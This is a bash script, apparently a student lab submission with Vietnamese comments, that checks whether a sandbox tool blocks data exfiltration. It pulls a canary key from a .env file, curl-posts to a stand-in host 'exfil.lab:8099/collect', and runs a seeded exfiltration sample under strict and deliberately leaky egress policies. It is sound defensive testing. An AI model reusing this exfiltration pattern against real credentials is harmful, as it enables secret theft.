#!/usr/bin/env bash
# Bài 2.1 · đối chứng dương + seeded exfil. Chạy từ thư mục gốc repo:
#   bash submission/2A202604005/evidence/run_part2_1.sh
set -u
E=submission/2A202604005/evidence
export LOGIX_API_KEY=$(grep -o 'LOGIX_CANARY_[0-9a-f]*' workspace/.env)

start_listener() {   # $1 = file log riêng
  : > "$1"
  python3 lab/listener.py 8099 >> "$1" 2>/dev/null &
  LPID=$!
  for _ in $(seq 20); do curl -s -o /dev/null http://127.0.0.1:8099/ready 2>/dev/null && break; sleep 0.2; done
  : > "$1"           # bỏ request kiểm tra sẵn sàng, log bắt đầu sạch
}
stop_listener() { kill "$LPID" 2>/dev/null; wait "$LPID" 2>/dev/null; }

{
  echo "canary: $LOGIX_API_KEY"
  echo "date:   $(date -Iseconds)   srt $(srt --version)"
  echo "resolve exfil.lab: $(getent hosts exfil.lab)"
  echo

  # (a) Đối chứng dương: NGOÀI sandbox, listener phải nhận ping
  L=$E/2.1-listener-ping.txt
  start_listener "$L"
  echo "### (a) Đối chứng dương — curl NGOÀI sandbox"
  echo "\$ curl -sS -o /dev/null -w '%{http_code}' -X POST http://exfil.lab:8099/collect -d ping"
  curl -sS -o /dev/null -w '%{http_code}\n' -X POST http://exfil.lab:8099/collect -d ping
  sleep 0.5; stop_listener
  echo "listener ($L):"; sed 's/^/    /' "$L"
  echo

  # (b) seeded_exfil trong srt-allow.json: phải bị chặn, listener trống
  L=$E/2.1-listener-allow.txt
  start_listener "$L"
  echo "### (b) seeded_exfil.py trong lab/srt-allow.json"
  echo "\$ srt --settings lab/srt-allow.json -- python3 lab/samples/seeded_exfil.py"
  srt --settings lab/srt-allow.json -- python3 lab/samples/seeded_exfil.py; echo "(exit $?)"
  sleep 0.5; stop_listener
  echo "listener ($L): $(wc -l < "$L") dòng"; sed 's/^/    /' "$L"
  echo "\$ python3 secrets/canary.py scan $L"
  python3 secrets/canary.py scan "$L"; echo "(exit $?)"
  echo

  # (c) Đối chứng dương cho (b): cùng script, egress cố ý hở → canary phải lọt
  L=$E/2.1-listener-leaky.txt
  start_listener "$L"
  echo "### (c) Đối chứng dương cho (b) — cùng script trong lab/srt-leaky.json"
  echo "\$ srt --settings lab/srt-leaky.json -- python3 lab/samples/seeded_exfil.py"
  srt --settings lab/srt-leaky.json -- python3 lab/samples/seeded_exfil.py; echo "(exit $?)"
  sleep 0.5; stop_listener
  echo "listener ($L):"; sed 's/^/    /' "$L"
  echo "\$ python3 secrets/canary.py scan $L"
  python3 secrets/canary.py scan "$L"; echo "(exit $?)"
} > "$E/2.1-output.txt" 2>&1
cat "$E/2.1-output.txt"
